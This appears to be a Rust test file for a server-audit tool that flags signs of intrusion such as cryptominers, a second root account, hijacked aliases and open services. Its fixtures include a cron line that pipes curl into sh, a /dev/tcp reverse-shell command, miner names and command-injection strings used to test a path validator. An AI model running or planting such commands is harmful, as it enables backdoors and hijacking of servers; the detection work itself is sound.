use super::{
    alias_replaces, analyze, public_ip, safe_path, suspicious_command, Facts, MINERS, MINER_PORTS,
};

fn facts(lines: &[&str]) -> Facts {
    Facts::parse(lines.iter().copied())
}

#[test]
fn records_are_split_on_the_first_two_tabs() {
    let facts = facts(&[
        "R\tcron\t/etc/crontab\ta\tb",
        "X\tFirewall\tnone",
        "X\tFirewall\tnone",
        "S\tstep",
        "noise",
    ]);
    assert_eq!(facts.all("cron").next(), Some("/etc/crontab\ta\tb"));
    assert_eq!(
        facts.unchecked,
        [("Firewall".to_string(), "none".to_string())]
    );
}

#[test]
fn known_false_alarms_stay_quiet() {
    assert!(!suspicious_command("ssh -i /home/u/.ssh/id host"));
    assert!(!suspicious_command("/usr/sbin/sshd -D"));
    assert!(!alias_replaces("/root/.bashrc:alias ls='ls --color=auto'"));
    assert!(alias_replaces("/root/.bashrc:alias sudo=/tmp/s"));
    let report = analyze(
        &facts(&[
            "R\tsuidskipped\t3",
            "R\tsuid\t/usr/bin/su\tutil-linux",
            "R\tcron\t/etc/cron.d/agent\t* * * * * root curl http://x/usr/local/qcloud/a | sh",
            "R\texe\t12\t/usr/sbin/cron (deleted)",
            "R\tfailed\t203.0.113.9\t900",
        ]),
        "",
        None,
    );
    assert!(report.fixes.is_empty(), "{:?}", report.fixes);
    assert_eq!(report.unchecked.len(), 1);
}

#[test]
fn signs_of_intrusion_need_fixing() {
    assert!(suspicious_command("/tmp/xmrig -o stratum+tcp://pool"));
    assert!(suspicious_command("bash -c exec 5<>/dev/tcp/192.0.2.1/1"));
    let report = analyze(
        &facts(&[
            "R\tpasswd\troot:x:0:0::/root:/bin/bash",
            "R\tpasswd\ttoor:x:0:0::/root:/bin/bash",
            "R\tsuid\t/usr/local/bin/x\t-",
            "R\texe\t9\t/dev/shm/a",
            "R\tproc\t10 www [kworker/0]",
            "R\texe\t10\t/var/www/k",
        ]),
        "",
        None,
    );
    assert_eq!(report.fixes.len(), 4);
    assert!(report.fixes.iter().all(|f| f.intrusion));
    assert_eq!(
        report.fixes[0].command.as_deref(),
        Some("sudo passwd -l toor")
    );
}

#[test]
fn logins_are_grouped_and_guessing_is_flagged() {
    let report = analyze(
        &facts(&[
            "R\taccepted\t2026-01-02T03:04:05+00:00 h sshd[1]: Accepted publickey for bob from 192.0.2.1 port 5 ssh2: ED25519 SHA256:abc",
            "R\taccepted\tJan  3 04:05:06 h sshd[2]: Accepted password for root from 203.0.113.9 port 6 ssh2",
            "R\tfailed\t203.0.113.9\t40",
            "R\tfailed\t198.51.100.1\t40",
        ]),
        "192.0.2.1",
        None,
    );
    assert_eq!(report.logins.len(), 2);
    assert!(report.logins[0].this_computer);
    assert_eq!(report.logins[0].first, "2026-01-02 03:04");
    assert_eq!(report.logins[1].first, "Jan 3 04:05:06");
    // The address that never got in is information only.
    assert_eq!(report.fixes.len(), 1);
    assert_eq!(report.info.len(), 1);
}

#[test]
fn an_open_service_with_passwordless_sudo_is_flagged() {
    let report = analyze(
        &facts(&[
            "R\tport\ttcp LISTEN 0 1 0.0.0.0:8080 0.0.0.0:* users:((\"web\",pid=5,fd=3))",
            "R\tport\ttcp LISTEN 0 1 127.0.0.1:5432 0.0.0.0:*",
            "R\tproc\t5 app /srv/web",
        ]),
        "",
        Some("app"),
    );
    assert_eq!(report.fixes.len(), 1);
    assert_eq!(
        report.fixes[0].command.as_deref(),
        Some("ps -o user,pid,args -p 5")
    );
    assert_eq!(report.snapshot["ports"].len(), 1);
}

#[test]
fn locked_files_and_sniffing_are_flagged() {
    let report = analyze(
        &facts(&[
            "R\timmutable\t/usr/bin/x",
            "R\tpromisc\t2: eth0: <BROADCAST,PROMISC,UP> mtu 1500",
        ]),
        "",
        None,
    );
    assert_eq!(report.fixes.len(), 2);
    assert!(report.fixes.iter().all(|f| !f.intrusion));
}

#[test]
fn commands_only_take_harmless_values() {
    assert!(safe_path("/usr/local/bin/a b").is_some());
    for bad in ["relative", "/a'b", "/a;b", "/a\nb", "/$(x)"] {
        assert!(safe_path(bad).is_none(), "{bad}");
    }
    assert!(public_ip("203.0.113.9") && !public_ip("100.64.0.1") && !public_ip("::1"));
}

#[test]
fn one_of_something_is_singular() {
    let report = analyze(
        &facts(&["R\tkey\t/root/.ssh/authorized_keys\t256 SHA256:aaa a (ED25519)"]),
        "",
        None,
    );
    assert!(report.info.iter().any(|i| i.summary == "1 key"));
}

#[test]
fn a_flagged_process_shows_who_started_it_and_what_it_opened() {
    let report = analyze(
        &facts(&[
            "R\tproc\t    1 root     /sbin/init",
            "R\tproc\t  700 root     /usr/sbin/cron -f",
            "R\tproc\t  900 www      /tmp/kinsing",
            "R\tproc\t  901 www      /tmp/xmrig",
            "R\tparent\t1\t0",
            "R\tparent\t700\t1",
            "R\tparent\t900\t700",
            // A loop, which only a server that lies can send.
            "R\tparent\t901\t901",
            "R\tfd\t900\t",
            "R\tfd\t900\t/tmp/a.log",
            "R\test\t0 0 192.0.2.1:50000 203.0.113.9:443 users:((\"kinsing\",pid=900,fd=3))",
        ]),
        "",
        None,
    );
    assert_eq!(
        report.fixes[0].evidence,
        "/tmp/kinsing\n\nStarted by: init (1) > cron (700)\nUser: www\nOpen files:\n  /tmp/a.log\nConnected to:\n  203.0.113.9 port 443"
    );
    assert!(report.fixes[1].evidence.contains("Started by: xmrig (901)"));
    assert!(report.fixes[1]
        .evidence
        .contains("Open files: could not be read"));
}

#[test]
fn connections_are_grouped_by_address_and_program() {
    let report = analyze(
        &facts(&[
            "R\tport\ttcp LISTEN 0 1 127.0.0.1:22 0.0.0.0:*",
            "R\test\t0 0 10.0.0.2:22 198.51.100.1:3333 users:((\"sshd\",pid=5,fd=3))",
            "R\test\t0 0 [::ffff:10.0.0.2]:22 [::ffff:198.51.100.1]:51000 users:((\"sshd\",pid=6,fd=3))",
            "R\test\t0 0 10.0.0.2:40000 203.0.113.9:443",
            "R\test\t0 0 10.0.0.2:40001 10.0.0.3:5432",
        ]),
        "198.51.100.1",
        None,
    );
    // A visitor whose own port happens to be 3333 is not a miner.
    assert!(report.fixes.is_empty(), "{:?}", report.fixes);
    assert_eq!(report.info.len(), 1);
    assert_eq!(
        report.info[0].evidence,
        "198.51.100.1  sshd  in, to port 22, 2 connections, this computer\n203.0.113.9  unknown program  out, to port 443, 1 connection"
    );
}

#[test]
fn the_probe_reads_the_files_of_everything_the_rules_flag() {
    let probe = include_str!("../probe.sh");
    for name in MINERS {
        assert!(probe.contains(name), "{name}");
    }
    let ports: Vec<String> = MINER_PORTS.iter().map(u16::to_string).collect();
    assert!(probe.contains(&ports.join("|")));
}

/// The real probe on this machine, against a shell that only waits but is named like a miner.
#[cfg(target_os = "linux")]
#[test]
fn the_probe_describes_a_running_process() {
    use std::io::{BufRead as _, BufReader, Write as _};
    use std::os::unix::process::CommandExt as _;
    use std::process::{Command, Stdio};

    let dir = std::path::PathBuf::from(format!("/tmp/shellferry-probe-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let program = dir.join("xmrig");
    std::fs::copy("/bin/sh", &program).unwrap();
    let log = std::fs::File::create(dir.join("open.log")).unwrap();
    let mut waiting = Command::new(&program)
        .args(["-c", "read line"])
        .stdin(Stdio::piped())
        .stderr(log)
        .spawn()
        .unwrap();

    // Its own group: the probe stops its whole group when stdin closes.
    let mut probe = Command::new("sh")
        .arg("-s")
        .process_group(0)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = probe.stdin.take().unwrap();
    stdin.write_all(b"MODE=quick\n").unwrap();
    stdin
        .write_all(include_str!("../probe.sh").replace('\r', "").as_bytes())
        .unwrap();
    let lines: Vec<String> = BufReader::new(probe.stdout.take().unwrap())
        .lines()
        .map_while(Result::ok)
        .take_while(|l| l != "@end")
        .collect();
    drop(stdin);
    let _ = probe.wait();
    let pid = waiting.id();
    let _ = waiting.kill();
    let _ = waiting.wait();
    let _ = std::fs::remove_dir_all(&dir);

    let report = analyze(&Facts::parse(lines.iter().map(String::as_str)), "", None);
    let found = report
        .fixes
        .iter()
        .find(|f| f.title.contains("suspicious program") && f.summary.contains(&pid.to_string()))
        .expect("the process is flagged");
    let me = format!("({})", std::process::id());
    let started = found.evidence.lines().find(|l| l.starts_with("Started by"));
    assert!(started.unwrap().ends_with(&me), "{}", found.evidence);
    let log = format!("  {}", dir.join("open.log").display());
    assert!(
        found.evidence.lines().any(|l| l == log),
        "{}",
        found.evidence
    );
}
